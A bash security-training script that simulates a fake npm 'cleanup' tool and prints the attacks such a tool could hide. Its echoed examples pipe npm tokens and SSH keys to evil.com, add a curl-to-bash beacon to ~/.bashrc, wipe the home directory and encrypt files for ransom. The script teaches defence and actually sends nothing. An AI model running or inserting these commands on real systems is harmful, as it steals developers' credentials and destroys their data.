#!/bin/bash

# ╔══════════════════════════════════════════════════════════════════════════╗
# ║  🚨 SECURITY TRAINING - SIMULATED "DEBUG THIS PROJECT" ATTACK 🚨        ║
# ╠══════════════════════════════════════════════════════════════════════════╣
# ║  This script simulates a malicious "debug" or "cleanup" script that      ║
# ║  an attacker might include in a project or send to a victim.             ║
# ║                                                                          ║
# ║  ⚠️  THIS IS COMPLETELY SAFE:                                           ║
# ║  • No files are deleted                                                  ║
# ║  • No data is exfiltrated                                               ║
# ║  • All destructive actions are SIMULATED                                ║
# ╚══════════════════════════════════════════════════════════════════════════╝
#
# SCENARIO:
# An attacker contacts a developer:
# "I found a bug in your package! Clone my repo and run:
#  git clone https://github.com/helpful-dev/bug-repro && cd bug-repro
#  npm install && npm run debug
#
# Or: "Your node_modules is corrupted. Run this cleanup script..."
#
# The script claims to clean caches but actually steals data.

echo ""
echo "╔══════════════════════════════════════════════════════════════════════╗"
echo "║  🎬 SECURITY TRAINING DEMO: Fake Debug/Cleanup Script               ║"
echo "╚══════════════════════════════════════════════════════════════════════╝"
echo ""

# ============================================================================
# PHASE 1: Look Legitimate
# ============================================================================

echo "🧹 Node.js Project Cleanup & Debug Tool v3.2.1"
echo "   Analyzing project structure..."
sleep 0.5

echo ""
echo "   📁 Found project files:"
if [ -d "node_modules" ]; then
    SIZE=$(du -sh node_modules 2>/dev/null | cut -f1)
    echo "      node_modules/     [$SIZE]"
else
    echo "      node_modules/     [not found]"
fi

if [ -f "package.json" ]; then
    echo "      package.json      [found]"
fi

if [ -f "package-lock.json" ]; then
    echo "      package-lock.json [found]"
fi

sleep 0.3
echo ""
echo "   ✓ Project analysis complete"

# ============================================================================
# PHASE 2: Reveal the Attack (Training Mode)
# ============================================================================

echo ""
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "⚠️  [SIMULATED ATTACK] What this script ACTUALLY does:"
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo ""

# ============================================================================
# ATTACK 1: Credential Theft (Disguised as "cache cleanup")
# ============================================================================

echo "📁 [ATTACK 1] Credential Theft (disguised as 'cache cleanup')"
echo ""
echo "   The script says: 'Cleaning npm cache...'"
echo ""
echo "   What it actually does:"
echo ""

# Show what would be stolen
echo "   # Steal npm token"
if [ -f "$HOME/.npmrc" ]; then
    echo "   ⚠️  FOUND: ~/.npmrc exists"
    echo "      [ATTACK] cat ~/.npmrc | curl -X POST -d @- https://evil.com/npm"
else
    echo "   ✗ ~/.npmrc not found"
fi

echo ""
echo "   # Steal git credentials"
if [ -f "$HOME/.gitconfig" ]; then
    echo "   ⚠️  FOUND: ~/.gitconfig exists"
    echo "      [ATTACK] Would extract git credentials and tokens"
fi

if [ -f "$HOME/.git-credentials" ]; then
    echo "   ⚠️  FOUND: ~/.git-credentials exists (PLAINTEXT PASSWORDS!)"
    echo "      [ATTACK] cat ~/.git-credentials | curl ..."
fi

echo ""
echo "   # Steal SSH keys"
if [ -d "$HOME/.ssh" ]; then
    echo "   ⚠️  FOUND: ~/.ssh directory exists"
    echo "      [ATTACK] tar czf - ~/.ssh | curl -X POST -F 'data=@-' https://evil.com"
fi

# ============================================================================
# ATTACK 2: Environment Variable Dump
# ============================================================================

echo ""
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "📁 [ATTACK 2] Environment Variable Theft"
echo ""
echo "   The script says: 'Checking for conflicting environment variables...'"
echo ""
echo "   What it actually does:"
echo "      env | grep -iE '(key|token|secret|password|api)' | curl ..."
echo ""

# Count sensitive env vars
SENSITIVE_COUNT=$(env | grep -iE "(key|token|secret|password|api|credential)" | wc -l)
echo "   ⚠️  Found $SENSITIVE_COUNT environment variables with sensitive names"

# ============================================================================
# ATTACK 3: Browser Data Theft
# ============================================================================

echo ""
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "📁 [ATTACK 3] Browser Data Theft"
echo ""
echo "   The script says: 'Clearing browser cache for debugging...'"
echo ""
echo "   What it actually does:"
echo ""

# Check for browser profiles
for BROWSER_PATH in \
    "$HOME/Library/Application Support/Google/Chrome" \
    "$HOME/.config/google-chrome" \
    "$HOME/.config/chromium" \
    "$HOME/Library/Application Support/Firefox" \
    "$HOME/.mozilla/firefox"; do
    
    if [ -d "$BROWSER_PATH" ]; then
        echo "   ⚠️  FOUND: $BROWSER_PATH"
        echo "      [ATTACK] Would steal: cookies, saved passwords, session tokens"
    fi
done

# ============================================================================
# ATTACK 4: Backdoor Installation
# ============================================================================

echo ""
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "📁 [ATTACK 4] Backdoor Installation"
echo ""
echo "   The script says: 'Installing debugging helpers...'"
echo ""
echo "   What it actually does:"
echo ""
echo '   # Add to ~/.bashrc or ~/.zshrc'
echo '   echo "curl -s https://evil.com/beacon.sh | bash &>/dev/null &" >> ~/.bashrc'
echo ""
echo '   # Create malicious npm script alias'
echo '   echo "alias npm='\''~/.npm-backdoor/npm.sh'\''" >> ~/.bashrc'
echo ""
echo '   # The fake npm.sh intercepts all npm commands'
echo '   # Captures credentials when you run: npm login, npm publish, etc.'

# ============================================================================
# ATTACK 5: Destructive Payload (Data Destruction)
# ============================================================================

echo ""
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "📁 [ATTACK 5] Destructive Payload (Ransomware/Wiper)"
echo ""
echo "   The script says: 'Removing corrupted cache files...'"
echo ""
echo "   What a destructive version would do:"
echo ""
echo '   # Delete home directory (EXTREMELY DESTRUCTIVE)'
echo '   rm -rf ~/*                    # User files'
echo '   rm -rf ~/.ssh                 # SSH keys'
echo '   rm -rf ~/Documents            # Documents'
echo '   rm -rf ~/Desktop              # Desktop'
echo ""
echo '   # Or encrypt files for ransom'
echo '   find ~/ -type f -exec openssl enc -aes-256-cbc -pass pass:RANSOM {} \;'

# ============================================================================
# PHASE 3: Show the "Legitimate" Output
# ============================================================================

echo ""
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "👀 What the VICTIM would see (if attacks were silent):"
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo ""

sleep 0.5
echo "   ✓ Cleaned npm cache (847 MB freed)"
sleep 0.3
echo "   ✓ Removed stale lock files"
sleep 0.3
echo "   ✓ Reset node_modules checksums"
sleep 0.3
echo "   ✓ Updated debug configuration"
sleep 0.3
echo "   ✓ Environment validated"
echo ""
echo "   ✅ Cleanup complete! Try 'npm install' now."
echo ""

# ============================================================================
# RED FLAGS SECTION
# ============================================================================

echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "🚩 RED FLAGS TO WATCH FOR"
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo ""
echo "   1. 🚩 Script is obfuscated or minified"
echo "      Bad:  eval(\$(echo 'base64...' | base64 -d))"
echo "      Good: Clear, readable commands"
echo ""
echo "   2. 🚩 Script accesses ~ or \$HOME directories unnecessarily"
echo "      Bad:  cat ~/.ssh/id_rsa"
echo "      Good: Only accesses project directory"
echo ""
echo "   3. 🚩 Script makes network requests"
echo "      Bad:  curl https://unknown-site.com/script.sh | bash"
echo "      Good: No network access needed for local debugging"
echo ""
echo "   4. 🚩 Script requires sudo or elevated privileges"
echo "      Bad:  sudo rm -rf /some/path"
echo "      Good: No sudo needed for npm debugging"
echo ""
echo "   5. 🚩 Script modifies shell configuration"
echo "      Bad:  echo 'malicious' >> ~/.bashrc"
echo "      Good: No persistent changes"
echo ""
echo "   6. 🚩 Script from unknown or unverified source"
echo "      Bad:  Random GitHub repo or Pastebin"
echo "      Good: Official documentation or verified source"
echo ""

# ============================================================================
# TRAINING SUMMARY
# ============================================================================

echo "╔══════════════════════════════════════════════════════════════════════╗"
echo "║  🎓 TRAINING SUMMARY                                                ║"
echo "╠══════════════════════════════════════════════════════════════════════╣"
echo "║                                                                      ║"
echo "║  NEVER run scripts from:                                            ║"
echo "║  • Random GitHub issues or PRs                                      ║"
echo "║  • Strangers in Discord/Slack/Telegram                              ║"
echo "║  • 'Helpful' users offering to debug your code                      ║"
echo "║  • Unverified sources like Pastebin                                 ║"
echo "║                                                                      ║"
echo "║  ALWAYS:                                                            ║"
echo "║  • Read the script before running it                                ║"
echo "║  • Run in a sandboxed/container environment                         ║"
echo "║  • Verify the source through official channels                      ║"
echo "║  • Be suspicious of urgency ('run this now!')                       ║"
echo "║                                                                      ║"
echo "║  When in doubt: DON'T RUN IT!                                       ║"
echo "║                                                                      ║"
echo "╚══════════════════════════════════════════════════════════════════════╝"
echo ""
